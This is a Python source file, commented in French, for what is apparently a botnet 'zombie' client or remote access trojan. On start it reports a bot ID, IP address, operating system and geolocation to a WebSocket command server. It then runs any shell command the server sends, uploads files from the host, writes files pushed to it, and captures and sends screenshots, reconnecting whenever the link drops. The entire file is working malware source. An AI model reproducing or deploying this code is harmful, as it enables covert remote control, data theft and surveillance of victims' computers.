import os
import platform
import time
import json
import threading
import subprocess
import logging
import configparser
from websocket import create_connection, WebSocket
import geocoder
import uuid

# Chargement de la configuration
config = configparser.ConfigParser()
config.read('import.properties')

# Configuration du serveur
SERVER_URL = config['DEFAULT'].get('SERVER_URL')
ZOMBIE_ID = f"zombie-{uuid.uuid4().hex[:6]}"
WEBSOCKET_URL = config['DEFAULT'].get('WEBSOCKET_URL')

# Configuration des logs
logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")

logging.info(f"SERVER_URL: {SERVER_URL}")
logging.info(f"WEBSOCKET_URL: {WEBSOCKET_URL}")

def get_check_in_info():
    """Récupère les informations de géolocalisation et système pour le check-in."""
    try:
        g = geocoder.ip('me')
        return {
            "id": ZOMBIE_ID,
            "ip": g.ip if g else "Inconnue",
            "os": platform.system(),
            "geolocation": {
                "latitude": g.latlng[0] if g and g.latlng else 0,
                "longitude": g.latlng[1] if g and g.latlng else 0,
                "city": g.city if g else "Inconnue",
                "country": g.country if g else "Inconnue",
            },
        }
    except Exception as e:
        logging.error(f"Erreur lors de la récupération des informations de géolocalisation : {e}")
        return {
            "id": ZOMBIE_ID,
            "ip": "Inconnue",
            "os": platform.system(),
            "geolocation": {
                "latitude": 0,
                "longitude": 0,
                "city": "Inconnue",
                "country": "Inconnue",
            },
        }

def execute_command(command, ws):
    try:
        if command.startswith("upload:"):
            file_name = command.split(":", 1)[1].strip()
            if os.path.exists(file_name):
                with open(file_name, "rb") as f:
                    ws.send_binary(f.read())
                ws.send(f"result:Fichier {file_name} envoyé")
            else:
                ws.send(f"result:Fichier {file_name} introuvable")
        elif command.startswith("download:"):
            file_name = command.split(":", 1)[1].strip()
            content = ws.recv()  # Attente du fichier
            with open(file_name, "wb") as f:
                f.write(content)
            ws.send(f"result:Fichier {file_name} reçu")
        elif command == "screenshot":
            result = take_screenshot(ws)
            ws.send(f"result:{result}")
        else:
            result = subprocess.run(command, shell=True, text=True, capture_output=True)
            if result.returncode == 0:
                ws.send(f"result:{result.stdout.strip()}")
            else:
                ws.send(f"result:Erreur: {result.stderr.strip()}")
    except Exception as e:
        ws.send(f"result:Erreur : {str(e)}")


def take_screenshot(ws):
    """Prend une capture d'écran et l'envoie via WebSocket."""
    try:
        import pyautogui
        file_name = f"screenshot_{ZOMBIE_ID}.png"
        screenshot = pyautogui.screenshot()
        screenshot.save(file_name)
        with open(file_name, "rb") as f:
            ws.send_binary(f.read())
        os.remove(file_name)
        return "Capture envoyée"
    except Exception as e:
        logging.error(f"Erreur lors de la capture d'écran : {e}")
        return "Erreur lors de la capture d'écran"


def start_websocket():
    """Établit une connexion WebSocket et écoute les commandes."""
    while True:
        try:
            logging.info("Connexion au serveur WebSocket...")
            ws = create_connection(WEBSOCKET_URL)
            ws.send(f"check_in:{json.dumps(get_check_in_info())}")
            logging.info(f"Connecté au serveur WebSocket en tant que {ZOMBIE_ID}")

            while True:
                try:
                    message = ws.recv()
                    execute_command(message, ws)
                except WebSocket.ConnectionClosed:
                    logging.warning("Connexion WebSocket fermée. Reconnexion...")
                    break
                except Exception as e:
                    logging.error(f"Erreur lors de la réception du message : {e}")
        except Exception as e:
            logging.error(f"Erreur WebSocket : {e}")
            time.sleep(5)


# Lancement du thread WebSocket
websocket_thread = threading.Thread(target=start_websocket, daemon=True)
websocket_thread.start()

# Boucle principale pour le maintien en vie
while True:
    time.sleep(30)
